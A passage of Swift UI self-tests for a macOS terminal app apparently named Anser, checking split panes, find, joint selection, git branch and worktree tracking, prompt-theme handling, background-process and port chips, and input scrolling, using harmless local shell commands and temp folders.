        // Late output in one pane moves only that pane's input.
        pane.run("sh -c 'sleep 0.6; printf \"split-late-1\\nsplit-late-2\\nsplit-late-3\\n\"' & # anser-selftest")
        _ = await wait(10) { (pane.surfaceView.viewportText() ?? "").contains("split-late-3") }
        // Checked every 0.15s while showing, once a second while the window is covered (a locked screen).
        _ = await wait(1.5) { inputGapBelowOutput(pane) > -1 }
        let lateGap = inputGapBelowOutput(pane)
        check("split one page: late output in one pane moves its input", lateGap > -1, "gap \(Int(lateGap)) · rows \(pane.docRows) atBottom \(pane.viewportAtBottom) cached \(pane.docCursorTop.map { Int($0) } ?? -1) term \(pane.surfaceView.frame) follow \(pane.followStatsForTest) timer \(pane.followTimerIntervalForTest ?? -1) doc \(pane.documentMode) scroll \(Int(pane.docScroll)) max \(Int(pane.docScrollMax))")
        // Scrolling one pane's page leaves the other alone.
        if let e = CGEvent(scrollWheelEvent2Source: nil, units: .pixel, wheelCount: 1, wheel1: 120, wheel2: 0, wheel3: 0).flatMap({ NSEvent(cgEvent: $0) }) {
            other.surfaceView.scrollWheel(with: e)
        }
        await settleBoth()
        let scrolledOne = other.docScroll > 1 && pane.docScroll < 0.5
        check("split one page: scrolling one pane's page leaves the other's alone", scrolledOne,
              "scrolled \(Int(other.docScroll)) · other \(Int(pane.docScroll))")
        other.scrollDocumentRows(-1000)
        wc.close(other)
        _ = await wait(5) { wc.focusedPane === pane }
        await settleBoth()
        let afterGap = inputGapBelowOutput(pane)
        check("split one page: after closing the split, the input is still under the output", afterGap > -1, "gap \(Int(afterGap))")
    }

    /// ⌘F finds in the output and in the input, and steps from one into the other.
    @MainActor
    static func findAcrossChecks(_ pane: PaneView) async {
        let s = pane.session
        pane.run("clear # anser-selftest")
        _ = await wait(10) { s.atPrompt && s.blocks.last?.command.hasPrefix("clear") == true }
        pane.run("printf 'f%s\\n' m-1 m-2 # anser-selftest")
        _ = await wait(10) { s.atPrompt && (pane.surfaceView.viewportText() ?? "").contains("fm-2") }
        pane.editor.setCommand("echo fm-a fm-b")
        pane.showFind()
        guard let fb = pane.findBar else { check("find across: bar", false); return }
        fb.searchForTest("fm-")
        let counted = await wait(4) { pane.searchTotal >= 2 && fb.totalMatches == pane.searchTotal + 2 }
        check("find: the count covers the output and the input", counted, "output \(pane.searchTotal) · all \(fb.totalMatches)")
        var reached = false
        for _ in 0..<(max(pane.searchTotal, 2) + 2) {
            fb.nextMatch()
            await sleep(0.25)
            if fb.inputIndex == 0 { reached = true; break }
        }
        let lm = pane.editor.layoutManager!
        let r0 = fb.inputMatches.first ?? NSRange(location: 0, length: 0)
        let lit = lm.temporaryAttribute(.backgroundColor, atCharacterIndex: r0.location, effectiveRange: nil) != nil
        fb.nextMatch(); await sleep(0.1)
        let second = fb.inputIndex == 1
        fb.nextMatch(); await sleep(0.25)
        let backToOutput = fb.inputIndex == nil
        check("find: ⏎ steps through the output into the input, highlights it, and wraps back",
              reached && lit && second && backToOutput, "reached \(reached) lit \(lit) second \(second) back \(backToOutput)")
        pane.hideFind()
        let cleared = lm.temporaryAttribute(.backgroundColor, atCharacterIndex: r0.location, effectiveRange: nil) == nil
        check("find: closing it clears the input's highlights", cleared)
        pane.editor.setTextForTests("")
    }

    /// A mouse selection across output and input, both ways; ⌘C's text has both parts.
    @MainActor
    static func jointSelectionChecks(_ pane: PaneView) async {
        let s = pane.session
        func settle() async { await sleep(0.3); pane.needsLayout = true; pane.layoutSubtreeIfNeeded() }
        guard let window = pane.window else { check("joint selection: window", false); return }
        pane.run("clear # anser-selftest")
        _ = await wait(10) { s.atPrompt && s.blocks.last?.command.hasPrefix("clear") == true }
        pane.run("printf 'joint-out-1\\njoint-out-2\\n' # anser-selftest")
        _ = await wait(10) { s.atPrompt && (pane.surfaceView.viewportText() ?? "").contains("joint-out-2") }
        pane.window?.makeFirstResponder(pane.editor)
        pane.editor.setCommand("echo joint-in-A\necho joint-in-B")
        await settle(); await settle()
        func mouse(_ type: NSEvent.EventType, _ p: NSPoint) -> NSEvent? {
            NSEvent.mouseEvent(with: type, location: p, modifierFlags: [], timestamp: ProcessInfo.processInfo.systemUptime,
                               windowNumber: window.windowNumber, context: nil, eventNumber: 0, clickCount: 1, pressure: type == .leftMouseUp ? 0 : 1)
        }
        let sv = pane.surfaceView
        let rows = Int(ghostty_surface_size(sv.surface!).rows)
        let cellH = sv.bounds.height / CGFloat(max(1, rows))
        func rowPoint(_ text: String) -> NSPoint? {
            guard let r = (0..<rows).last(where: { sv.rowText($0)?.contains(text) == true }) else { return nil }
            return sv.convert(NSPoint(x: BlocksOverlayView.paddingX() + 1, y: sv.bounds.height - (CGFloat(r) + 0.5) * cellH), to: nil)
        }
        let ed = pane.editor, lm = ed.layoutManager!
        lm.ensureLayout(for: ed.textContainer!)
        func inputPoint(line: Int, x: CGFloat) -> NSPoint {
            let ns = ed.string as NSString
            var start = 0
            for _ in 0..<line { start = NSMaxRange(ns.lineRange(for: NSRange(location: start, length: 0))) }
            var r = lm.lineFragmentUsedRect(forGlyphAt: lm.glyphIndexForCharacter(at: start), effectiveRange: nil)
            r.origin.y += ed.textContainerInset.height
            return ed.convert(NSPoint(x: x < 0 ? r.maxX - 1 : r.minX + x, y: r.midY), to: nil)
        }
        // Output → input: from the first output line to the end of the input's first line.
        var downText = "no row"
        if let from = rowPoint("joint-out-1"), let d = mouse(.leftMouseDown, from) {
            let to = inputPoint(line: 0, x: -1)
            sv.mouseDown(with: d)
            if let m = mouse(.leftMouseDragged, NSPoint(x: from.x, y: (from.y + to.y) / 2)) { sv.mouseDragged(with: m) }
            if let m = mouse(.leftMouseDragged, to) { sv.mouseDragged(with: m) }
            if let u = mouse(.leftMouseUp, to) { sv.mouseUp(with: u) }
            downText = pane.jointSelectionText() ?? "nil"
        }
        let downOK = downText.contains("joint-out-1") && downText.contains("joint-out-2") && downText.hasSuffix("\necho joint-in-A")
            && !downText.contains("joint-in-B")
        check("one page: a drag from the output into the input selects both, and copies both", downOK, "\"\(downText)\"")
        // Input → output: from inside the input's second line up to the last output line.
        var upText = "no row"
        if let to = rowPoint("joint-out-2") {
            let from = inputPoint(line: 1, x: 12)
            if let m = mouse(.leftMouseDragged, to) { window.postEvent(m, atStart: false) }
            if let u = mouse(.leftMouseUp, to) { window.postEvent(u, atStart: false) }
            if let d = mouse(.leftMouseDown, from) { ed.mouseDown(with: d) }
            upText = pane.jointSelectionText() ?? "nil"
        }
        let upOK = upText.hasPrefix("joint-out-2\necho joint-in-A\n")
        let upClean = !upText.contains("joint-out-1") && upText.contains("echo joint-in-A\n") && !upText.contains("joint-in-B")
        check("one page: a drag from the input up into the output selects both, and copies both", upOK && upClean, "\"\(upText)\"")
        // A drag inside the input alone selects just like before; a click puts the caret.
        do {
            let from = inputPoint(line: 0, x: 0), to = inputPoint(line: 0, x: -1)
            if let m = mouse(.leftMouseDragged, to) { window.postEvent(m, atStart: false) }
            if let u = mouse(.leftMouseUp, to) { window.postEvent(u, atStart: false) }
            if let d = mouse(.leftMouseDown, from) { ed.mouseDown(with: d) }
            let sel = (ed.string as NSString).substring(with: ed.selectedRange())
            if let u = mouse(.leftMouseUp, to) { window.postEvent(u, atStart: false) }
            if let d = mouse(.leftMouseDown, to) { ed.mouseDown(with: d) }
            let caret = ed.selectedRange()
            check("one page: a drag inside the input selects as before, a click places the caret",
                  sel == "echo joint-in-A" && caret.length == 0 && caret.location == 15 && pane.jointSelectionText() == nil,
                  "\"\(sel)\" · caret \(caret)")
        }
        // Typing ends it.
        ed.insertText("x", replacementRange: ed.selectedRange())
        await findAcrossChecks(pane)
        check("one page: typing ends a joint selection", pane.jointSelectionText() == nil)
        ed.setTextForTests("")
        await settle()
    }

    /// A branch switched outside the tab (another app, another tab) shows without a new prompt.
    @MainActor
    static func branchWatchChecks(_ pane: PaneView, tmp: String) async {
        let s = pane.session
        let repo = (tmp as NSString).appendingPathComponent("anser-selftest-branch-watch")
        try? FileManager.default.removeItem(atPath: repo)
        try? FileManager.default.createDirectory(atPath: repo, withIntermediateDirectories: true)
        func git(_ args: [String]) {
            let p = Process()
            p.executableURL = URL(fileURLWithPath: "/usr/bin/git")
            p.arguments = ["-C", repo, "-c", "user.name=anser-selftest", "-c", "user.email=selftest@example.invalid"] + args
            p.standardOutput = FileHandle.nullDevice; p.standardError = FileHandle.nullDevice
            try? p.run(); p.waitUntilExit()
        }
        git(["init", "-q", "-b", "main"])
        git(["commit", "-q", "--allow-empty", "-m", "init"])
        _ = await wait(10) { s.atPrompt }
        pane.run("cd \(ShellLexer.escape(repo)) # anser-selftest")
        // In the repo for real: the cd has finished (the tab may already have been on another repo's main).
        let onMain = await wait(10) {
            s.atPrompt && s.blocks.last?.command.contains("anser-selftest-branch-watch") == true && s.gitBranch == "main"
        }
        await sleep(0.4)
        let blocks = s.blocks.count, rereads = s.gitHeadRereads
        // main's pull request is showing; it mustn't stay next to the other branch.
        pane.pullRequest = GitInfo.parsePullRequest(#"{"number": 4242, "title": "main's PR", "state": "OPEN"}"#)
        pane.refreshBar()
        // Switched by another program: no command runs in this tab.
        git(["checkout", "-q", "-b", "anser-selftest-elsewhere"])
        let followed = await wait(5) { s.gitBranch == "anser-selftest-elsewhere" }
        pane.layoutSubtreeIfNeeded()
        check("the old branch's pull request goes with it", pane.pullRequest?.number != 4242,
              "still showing #\(pane.pullRequest?.number ?? 0) on \(s.gitBranch ?? "nil")")
        check("a branch switched outside the tab shows without a new prompt",
              onMain && followed && s.blocks.count == blocks && s.gitHeadRereads > rereads && (pane.branchChipTooltip != nil),
              "main=\(onMain) branch=\(s.gitBranch ?? "nil") blocks \(blocks)→\(s.blocks.count) rereads \(rereads)→\(s.gitHeadRereads)")
        pane.run("cd \(ShellLexer.escape(tmp)) # anser-selftest")
        _ = await wait(10) { s.atPrompt }
        try? FileManager.default.removeItem(atPath: repo)
    }

    /// Worktrees: listed from the repo, the add command makes one, and a tab in it says so.
    @MainActor
    static func worktreeChecks(_ pane: PaneView, tmp: String) async {
        let s = pane.session
        let base = (tmp as NSString).appendingPathComponent("anser-selftest-worktrees")
        let repo = base + "/app"
        try? FileManager.default.removeItem(atPath: base)
        try? FileManager.default.createDirectory(atPath: repo, withIntermediateDirectories: true)
        func git(_ args: [String]) {
            let p = Process()
            p.executableURL = URL(fileURLWithPath: "/usr/bin/git")
            p.arguments = ["-C", repo, "-c", "user.name=anser-selftest", "-c", "user.email=selftest@example.invalid"] + args
            p.standardOutput = FileHandle.nullDevice; p.standardError = FileHandle.nullDevice
            try? p.run(); p.waitUntilExit()
        }
        git(["init", "-q", "-b", "main"])
        git(["commit", "-q", "--allow-empty", "-m", "init"])
        _ = await wait(10) { s.atPrompt }
        pane.run("cd \(ShellLexer.escape(repo)) # anser-selftest")
        _ = await wait(10) { s.atPrompt && s.gitBranch == "main" && s.cwd.hasSuffix("/app") }
        let path = GitWorktrees.suggestedPath(mainRoot: repo, branch: "anser-selftest/wt")
        check("a new worktree goes next to the repo", path == base + "/app-anser-selftest-wt", path)
        let gd = GitInfo.gitDir(for: repo) ?? ""
        let add = GitWorktrees.addCommand(path: path, branch: "anser-selftest/wt", newBranch: !GitWorktrees.branchExists("anser-selftest/wt", gitDir: gd), base: "main")
        pane.run(add + " && cd \(ShellLexer.escape(path)) # anser-selftest")
        let moved = await wait(10) { s.atPrompt && s.cwd.hasSuffix("/app-anser-selftest-wt") && s.gitBranch == "anser-selftest/wt" }
        let list = GitWorktrees.list(gitDir: GitInfo.gitDir(for: path) ?? "")
        check("worktrees are listed from the repo", list.map(\.title) == ["main", "anser-selftest/wt"] && list.first?.isMain == true,
              list.map(\.title).joined(separator: ", "))
        pane.refreshBar()
        check("the branch chip says when a tab is in a worktree", moved && pane.branchChipTooltip?.contains("worktree") == true, pane.branchChipTooltip ?? "-")
        pane.run("cd \(ShellLexer.escape(repo)) && " + GitWorktrees.removeCommand(path: path) + " # anser-selftest")
        let removed = await wait(10) { s.atPrompt && !FileManager.default.fileExists(atPath: path) }
        check("removing a worktree deletes its folder", removed && GitWorktrees.list(gitDir: gd).count == 1)
        pane.run("cd \(ShellLexer.escape(tmp)) # anser-selftest")
        _ = await wait(10) { s.atPrompt }
        try? FileManager.default.removeItem(atPath: base)
    }

    /// Room between commands: an empty row after each one, with the faint line drawn in it.
    @MainActor
    static func commandGapChecks(_ pane: PaneView) async {
        let s = pane.session
        _ = await wait(10) { s.atPrompt }
        pane.run("echo gap-one # anser-selftest")
        _ = await wait(5) { s.atPrompt && s.blocks.last?.command.contains("gap-one") == true }
        pane.run("echo gap-two # anser-selftest")
        _ = await wait(5) { s.atPrompt && s.blocks.last?.command.contains("gap-two") == true }
        await sleep(0.4)
        let gapRows = (pane.surfaceView.viewportText() ?? "").split(separator: "\n", omittingEmptySubsequences: false).map(String.init)
        let gapOneRow = gapRows.firstIndex { $0.hasPrefix("gap-one") }
        pane.blocksOverlay.refresh()
        pane.blocksOverlay.display()
        check("an empty row separates each command from the next, with the line in it",
              gapOneRow.map { $0 + 2 < gapRows.count && gapRows[$0 + 1].trimmingCharacters(in: .whitespaces).isEmpty && gapRows[$0 + 2].contains("gap-two") } == true
                && pane.blocksOverlay.lastGapLines > 0,
              gapOneRow.map { gapRows[$0..<min(gapRows.count, $0 + 3)].joined(separator: " ⏎ ") } ?? "no gap-one row")
    }

    /// A prompt theme that insists on running last (like powerlevel10k, sourced again with
    /// `source ~/.zshrc`) mustn't bring its prompt or the terminal's cursor back under the input.
    @MainActor
    static func themeOverrideChecks(_ wc: TerminalWindowController) async {
        let theme = NSTemporaryDirectory() + "anser-selftest-theme.zsh"
        try? """
        _fake_theme_precmd() {
            PROMPT=$'%~ ···· fake-theme-top\\n❯ fake-theme-line '
            [[ ${precmd_functions[-1]} != _fake_theme_precmd ]] && precmd_functions=(${precmd_functions:#_fake_theme_precmd} _fake_theme_precmd)
        }
        _fake_theme_line_init() { builtin print -rn -- $'\\e[?25h' }
        precmd_functions=(_fake_theme_do_nothing ${precmd_functions:#_fake_theme_precmd} _fake_theme_precmd)
        _fake_theme_do_nothing() { : }
        autoload -Uz add-zle-hook-widget && add-zle-hook-widget line-init _fake_theme_line_init
        """.write(toFile: theme, atomically: true, encoding: .utf8)
        wc.addTab(cwd: NSTemporaryDirectory())
        guard let p = wc.focusedPane else { check("a prompt theme that runs last stays hidden", false, "no tab"); return }
        _ = await wait(30) { p.session.integrated && p.session.atPrompt }
        p.run("source \(theme) # anser-selftest")
        _ = await wait(8) { p.session.atPrompt && p.session.blocks.last?.command.contains("anser-selftest-theme") == true }
        p.run("echo after-theme # anser-selftest")
        _ = await wait(8) { p.session.atPrompt && p.session.blocks.last?.command.contains("after-theme") == true }
        await sleep(0.8)
        let screen = p.surfaceView.viewportText() ?? ""
        check("a prompt theme that runs last doesn't show under the input", screen.contains("after-theme") && !screen.contains("fake-theme"),
              screen.split(separator: "\n").suffix(4).joined(separator: " ⏎ "))
        // The terminal's own cursor: hidden at a prompt (you type in Anser's input), shown for a running program.
        p.refreshBar()
        let hiddenAtPrompt = p.surfaceView.cursorHidden
        p.run("read -t 3 x; echo anser-selftest-read")
        let shownWhileRunning = await wait(3) { p.session.running != nil && !p.surfaceView.cursorHidden }
        let hiddenAfter = await wait(8) { p.session.atPrompt && p.surfaceView.cursorHidden }
        checkOnScreen("the terminal's cursor is hidden at a prompt and shown for a running program", hiddenAtPrompt && shownWhileRunning && hiddenAfter,
              "prompt \(hiddenAtPrompt) running \(shownWhileRunning) after \(hiddenAfter)")
        // Anser's line-init hook runs after the theme's (which shows the cursor).
        p.run("zstyle -a zle-line-init widgets w; print -r -- \"order=${(j:,:)${(@)${(@on)w}#<->:}}\" # anser-selftest")
        _ = await wait(8) { p.session.atPrompt && p.session.blocks.last?.command.contains("order=") == true }
        await sleep(0.5)
        let order = (p.surfaceView.viewportText() ?? "").split(separator: "\n").last { $0.hasPrefix("order=") }.map(String.init) ?? ""
        check("Anser hides the cursor after the theme shows it", order.hasSuffix("_anser_line_init") && order.contains("_fake_theme_line_init"), order)
        wc.closeTab(wc.tabs.count - 1)
        wc.window?.makeKeyAndOrderFront(nil)
        try? FileManager.default.removeItem(atPath: theme)
    }

    /// The sidebar's Running section and the chips about processes and ports.
    @MainActor
    static func processChecks(_ pane: PaneView, _ wc: TerminalWindowController) async {
        let s = pane.session
        let pm = ProcessMonitor.shared
        func scanned() async { await withCheckedContinuation { c in pm.scan { c.resume() } } }
        _ = await wait(10) { s.atPrompt }
        pm.forceDetail = true
        defer { pm.forceDetail = false; pm.cpuSeconds = 120 }

        // A background job shows under its tab, with its memory.
        pane.run("sleep 611 & echo anser-selftest-bg")
        var ok = await wait(8) { s.atPrompt }
        var found = false
        for _ in 0..<12 where !found { await sleep(0.5); await scanned(); found = pm.items(for: pane).contains { $0.name == "sleep" } }
        check("a background job shows under its tab", found, pm.items(for: pane).map(\.name).joined(separator: ", "))
        wc.sidebar.refresh(for: pane)
        ok = await wait(4) { wc.sidebar.runningRowTexts.contains("sleep") }
        let bg = pm.items(for: pane).first { $0.name == "sleep" }
        check("the sidebar's Running section lists it with its memory", ok && wc.sidebar.sectionTitles.contains { $0.hasPrefix("RUNNING") }
              && (bg.flatMap { wc.sidebar.processRowDetail($0.pid) }?.hasSuffix("MB") ?? false),
              wc.sidebar.sectionTitles.joined(separator: ", ") + " · " + wc.sidebar.runningRowTexts.joined(separator: ", "))
        // Something you double-forked from this tab still belongs to it; one from a tab you closed is left over.
        pane.run("( sleep 612 & ) ; echo anser-selftest-detached")
        _ = await wait(8) { s.atPrompt }
        var mine = false
        for _ in 0..<12 where !mine { await sleep(0.5); await scanned(); mine = pm.items(for: pane).contains { $0.commandLine == "sleep 612" } }
        check("a process detached from a tab still shows under it", mine, pm.items(for: pane).map { $0.commandLine ?? $0.name }.joined(separator: ", "))
        let all = Dictionary(ProcessScan.all().map { ($0.pid, $0) }, uniquingKeysWith: { a, _ in a })
        let shellP = all[s.shellPID]
        check("the shell's own helpers (prompt, git status) aren't listed", !pm.items(for: pane).contains { $0.name == "zsh" || $0.name == "git" },
              "shell \(s.shellPID) pgid \(shellP?.pgid ?? 0) tty \(shellP?.tty ?? 0) · " + pm.items(for: pane).map { i in
                  let p = all[i.pid]
                  return "\(i.name)[\(i.pid) ppid \(p?.ppid ?? 0) pgid \(p?.pgid ?? 0) tty \(p?.tty ?? 0) sid \(getsid(i.pid)) d\(i.depth)]"
              }.joined(separator: ", "))
        wc.addTab(cwd: NSTemporaryDirectory())
        let other = wc.focusedPane!
        _ = await wait(30) { other.session.integrated && other.session.atPrompt }
        await scanned()
        other.run("( nohup sleep 613 >/dev/null 2>&1 & ) ; echo anser-selftest-leaves-one")
        _ = await wait(8) { other.session.atPrompt }
        var before = false
        for _ in 0..<6 where !before { await sleep(0.5); await scanned(); before = pm.items(for: other).contains { $0.commandLine == "sleep 613" } }
        let beforeInfo = "before closing: under its tab \(before), output " + String((other.surfaceView.viewportText() ?? "").suffix(120)).replacingOccurrences(of: "\n", with: " ⏎ ")
        wc.closeTab(wc.tabs.count - 1)
        wc.window?.makeKeyAndOrderFront(nil)
        var left = false
        for _ in 0..<12 where !left { await sleep(0.5); await scanned(); left = pm.leftovers.contains { $0.commandLine == "sleep 613" } }
        let otherShell = other.session.shellPID
        check("a process left by a closed tab shows as left over", left, pm.leftovers.map { $0.commandLine ?? $0.name }.joined(separator: ", ")
              + " · \(beforeInfo) · closed shell \(otherShell) remembered \(pm.remembers(shell: otherShell)) · "
              + ProcessScan.all().filter { $0.name == "sleep" }.map { "sleep[\($0.pid) ppid \($0.ppid) pgid \($0.pgid) sid \(getsid($0.pid)) tty \($0.tty) age \(Int(Date().timeIntervalSince($0.started)))]" }.joined(separator: ", "))
        wc.sidebar.rebuildNow()
        check("left-over processes get their own heading", wc.sidebar.runningSubheadings.contains("Left over from closed tabs"),
              wc.sidebar.runningSubheadings.joined(separator: ", "))
        let sidebarWasOpen = wc.sidebarVisible
        if !sidebarWasOpen { wc.toggleSidebar() }
        wc.sidebar.rebuildNow()
        await sleep(0.4)
        snapView(wc.sidebar, "sidebar-running")
        if !sidebarWasOpen { wc.toggleSidebar() }
        let leftPIDs = pm.leftovers.filter { $0.commandLine == "sleep 613" }.map(\.pid)
        await withCheckedContinuation { c in ProcessMonitor.stop(leftPIDs) { c.resume() } }
        check("stopping a left-over process ends it", !leftPIDs.isEmpty && leftPIDs.allSatisfy { kill($0, 0) != 0 } && !pm.leftovers.contains { $0.commandLine == "sleep 613" })
        check("Anser won't stop its own shells or macOS", !ProcessMonitor.canStop(s.shellPID) && !ProcessMonitor.canStop(getpid()) && !ProcessMonitor.canStop(1))

        // A background process keeping a core busy gets a chip.
        pm.cpuSeconds = 2
        pane.run("yes anser-selftest > /dev/null & echo started")
        _ = await wait(8) { s.atPrompt }
        ok = false
        for _ in 0..<12 where !ok {
            await sleep(1); await scanned(); pane.refreshBar(); pane.layoutSubtreeIfNeeded()
            ok = pane.heavyChip.text.hasPrefix("yes ·") && pane.heavyChip.text.hasSuffix("% CPU")
        }
        check("a process running away gets a chip", ok, pane.heavyChip.text + " · " + pm.items(for: pane).map { "\($0.name) \(Int($0.cpu))%" }.joined(separator: ", "))
        snap(pane, "runaway-chip")
        await withCheckedContinuation { c in ProcessMonitor.stopAll(in: pane) { c.resume() } }
        ok = await wait(5) { pane.refreshBar(); return pm.items(for: pane).isEmpty && pane.heavyChip.text.isEmpty }
        check("Stop everything in this tab ends its jobs", ok, pm.items(for: pane).map(\.name).joined(separator: ", "))
        pm.cpuSeconds = 120

        // A command fails because its port is taken: the chip names what has it, and frees it.
        let port = 49000 + Int.random(in: 0..<900)
        pane.run("python3 -m http.server \(port) --bind 127.0.0.1 >/dev/null 2>&1 & echo anser-selftest-holder")
        _ = await wait(8) { s.atPrompt }
        var holding = false
        for _ in 0..<20 where !holding { await sleep(0.5); await scanned(); holding = pm.items(for: pane).contains { $0.ports.contains { $0.port == port } } }
        check("a server started in the background shows with its port", holding, pm.items(for: pane).map(\.title).joined(separator: ", "))
        pane.run("python3 -m http.server \(port) --bind 127.0.0.1 # anser-selftest")
        ok = await wait(12) { pane.portBusy?.owner != nil }
        pane.layoutSubtreeIfNeeded()
        check("a port-in-use failure names what holds the port", ok && pane.portChip.text.contains(":\(port) is taken by"),
              pane.portChip.text + " · " + (s.blocks.last?.command ?? ""))
        snap(pane, "port-busy-chip")
        if let b = pane.portBusy { pane.freePortAndRetry(b, rerun: false) }
        ok = await wait(8) { pane.portBusy == nil && !pm.items(for: pane).contains { !$0.ports.isEmpty } }
        check("the chip stops what holds the port", ok, pm.items(for: pane).map(\.title).joined(separator: ", "))
        ProcessMonitor.stopAll(in: pane)
        _ = await wait(6) { pm.scan(); return pm.items(for: pane).isEmpty }
    }

    /// A script of several lines, while it runs, shows as one row in the input card (not spilling over the output).
    @MainActor
    static func runningScriptChecks(_ pane: PaneView) async {
        _ = await wait(10) { pane.session.atPrompt }
        pane.editor.setTextForTests("export ANSER_ST=1\nsleep 3\necho anser-selftest-script-done")
        pane.editor.doCommand(by: #selector(NSResponder.insertNewline(_:)))
        let ok = await wait(5) { pane.needsLayout = true; pane.layoutSubtreeIfNeeded(); return pane.runningLabelText.contains("sleep 3") || pane.runningLabelText.contains("export") }
        await sleep(0.3)
        pane.layoutSubtreeIfNeeded()
        let text = pane.runningLabelText
        check("a running script shows as one row in the input", ok && !text.contains("\n") && pane.runningLabelFitsCard && text.contains("more") == false && text.contains("+"),
              "\"\(text)\" fits=\(pane.runningLabelFitsCard)")
        _ = await wait(10) { pane.session.atPrompt }
    }

    /// An input taller than the pane scrolls with the wheel or trackpad.
    @MainActor
    static func inputScrollChecks(_ pane: PaneView) async {
        let text = (1...200).map { "echo scroll-\($0) # anser-selftest" }.joined(separator: "\n")
        pane.editor.setTextForTests(text)
        _ = await wait(3) { pane.needsLayout = true; pane.layoutSubtreeIfNeeded(); return pane.editor.lineCount >= 100 }
        pane.editor.setSelectedRange(NSRange(location: (text as NSString).length, length: 0))
        pane.editor.scrollRangeToVisible(pane.editor.selectedRange())
        await sleep(0.2)
        let sv = pane.editorScroll
        let shown = sv.contentSize.height, content = pane.editor.frame.height
        let atEnd = sv.contentView.bounds.origin.y
        // A real wheel event, sent to whatever is under the pointer in the middle of the input.
        var target = "nothing"
        if let cg = CGEvent(scrollWheelEvent2Source: nil, units: .line, wheelCount: 1, wheel1: 8, wheel2: 0, wheel3: 0),
           let ev = NSEvent(cgEvent: cg), let root = pane.window?.contentView {
            let pt = root.convert(sv.convert(NSPoint(x: sv.bounds.midX, y: sv.bounds.midY), to: nil), from: nil)
            if let hit = root.hitTest(root.superview.map { root.convert(pt, to: $0) } ?? pt) {
                target = String(describing: Swift.type(of: hit))
                hit.scrollWheel(with: ev)
            }
        }
        await sleep(0.3)
        let after = sv.contentView.bounds.origin.y
        checkOnScreen("a long input scrolls", content > shown + 50 && atEnd > 0 && after < atEnd - 1,
              "content \(Int(content)) shown \(Int(shown)) at end \(Int(atEnd)) after wheel \(Int(after)) · wheel went to \(target)")
        // Output and input scroll as one document, input at the end.
        do {
            pane.editor.setTextForTests("")
            pane.run("seq 1 300 # anser-selftest")
            _ = await wait(10) { pane.session.atPrompt && pane.session.blocks.last?.command.hasPrefix("seq 1 300") == true }
            pane.window?.makeFirstResponder(pane.editor)
            pane.editor.setCommand(text)
            _ = await wait(3) { pane.needsLayout = true; pane.layoutSubtreeIfNeeded(); return pane.editor.lineCount >= 100 }
            await sleep(0.4)
            func wheel(_ dy: Int32) -> NSEvent? {
                CGEvent(scrollWheelEvent2Source: nil, units: .pixel, wheelCount: 1, wheel1: dy, wheel2: 0, wheel3: 0).flatMap { NSEvent(cgEvent: $0) }
            }
            func top() -> String { (pane.surfaceView.viewportText() ?? "").split(separator: "\n").first.map(String.init) ?? "" }
            _ = await wait(5) { pane.viewportAtBottom && sv.atEnd }
            let liveTop = top(), endY = sv.contentView.bounds.minY
            // Back, pointer over the output: the input (the end of the document) moves first.
            if let e = wheel(120) { pane.surfaceView.scrollWheel(with: e) }
            let inputFirst = await wait(2) { sv.contentView.bounds.minY < endY - 1 } && top() == liveTop
            // Keep going back over the input: past its first line, the terminal's history scrolls.
            for _ in 0..<80 { if let e = wheel(300) { sv.scrollWheel(with: e) }; await sleep(0.01) }
            await sleep(0.4)
            let reachedTop = sv.atTop, historyMoved = top() != liveTop
            // Forward over the input: the terminal comes back to live output first, then the input to its end.
            for _ in 0..<120 { if let e = wheel(-300) { sv.scrollWheel(with: e) }; await sleep(0.01) }
            await sleep(0.4)
            let backLive = top() == liveTop, backEnd = sv.atEnd
            checkOnScreen("output and input scroll as one: the input first, then the terminal's history, and back",
                  inputFirst && reachedTop && historyMoved && backLive && backEnd,
                  "input moved first \(inputFirst) · input at top \(reachedTop) · history moved \(historyMoved) (top row \(top())) · live again \(backLive) · input at end \(backEnd)")
        }
        // A huge command recalled or pasted: the input takes two thirds of the pane, scrolled to its end, caret there.
        pane.editor.setTextForTests("")
        _ = await wait(2) { pane.needsLayout = true; pane.layoutSubtreeIfNeeded(); return pane.editor.lineCount <= 1 }
        pane.window?.makeFirstResponder(pane.editor)
        pane.editor.setCommand(text)
        _ = await wait(3) { pane.needsLayout = true; pane.layoutSubtreeIfNeeded(); return pane.editor.lineCount >= 100 }
        await sleep(0.3)
        let paneH = pane.bounds.height - (pane.showsHeader ? PaneView.headerHeight : 0)
        let inputH = pane.card.frame.height + PaneView.cardMargin
        let share = inputH / max(paneH, 1)
        let caretAtEnd = pane.editor.selectedRange() == NSRange(location: (text as NSString).length, length: 0)
        let visible = sv.contentView.bounds
        let scrolledToEnd = visible.maxY >= pane.editor.frame.height - pane.editor.lineHeight * 1.5
        // No empty band under it: a long input that scrolls reaches down to the status strip (or the status row).
        let restsLow = pane.bar.frame.minY <= PaneView.statusHeight + PaneView.stripHeight + 0.5
        check("a long input leaves no empty band under it, and its line numbers stay inside it",
              restsLow && pane.gutterForTest.clipsToBounds,
              "input bottom \(Int(pane.bar.frame.minY)) · numbers clipped \(pane.gutterForTest.clipsToBounds)")
        check("a huge input takes at least two thirds of the pane, scrolled to the end with the caret there",
              share > 0.58 && caretAtEnd && scrolledToEnd && pane.editor.frame.height > visible.height + 50,
              "input \(Int(inputH)) of \(Int(paneH)) (\(Int(share * 100))%) · caret at end \(caretAtEnd) · showing \(Int(visible.minY))-\(Int(visible.maxY)) of \(Int(pane.editor.frame.height))")
        pane.editor.setTextForTests("")
        _ = await wait(2) { pane.needsLayout = true; pane.layoutSubtreeIfNeeded(); return pane.editor.lineCount <= 1 }
    }

    /// Resizing the window: the output re-wraps and the input area stays right under it.
    @MainActor
    static func resizeChecks(_ pane: PaneView, _ wc: TerminalWindowController) async {
        let s = pane.session
        guard let w = wc.window else { return }
        _ = await wait(20) { s.atPrompt }
        pane.run("printf 'first line\\n'; seq 1 8; printf '%.0s=' {1..140}; echo; echo 'last line' # anser-selftest")
        _ = await wait(10) { s.atPrompt && s.blocks.last?.command.hasPrefix("printf") == true }
        await sleep(1)
        let f0 = w.frame
        func report(_ name: String) async {
            pane.layoutSubtreeIfNeeded()
            let text = (pane.surfaceView.viewportText() ?? "").split(separator: "\n", omittingEmptySubsequences: false)
            let ob = pane.outputBottomForTest
            let clear: Bool
            if let ob { clear = pane.followTop != nil ? pane.inputTextTopForTest <= ob + 1 : pane.surfaceView.frame.minY >= pane.barTopForTest - 0.5 } else { clear = true }
            check("resize \(name): input area clear of output", clear,
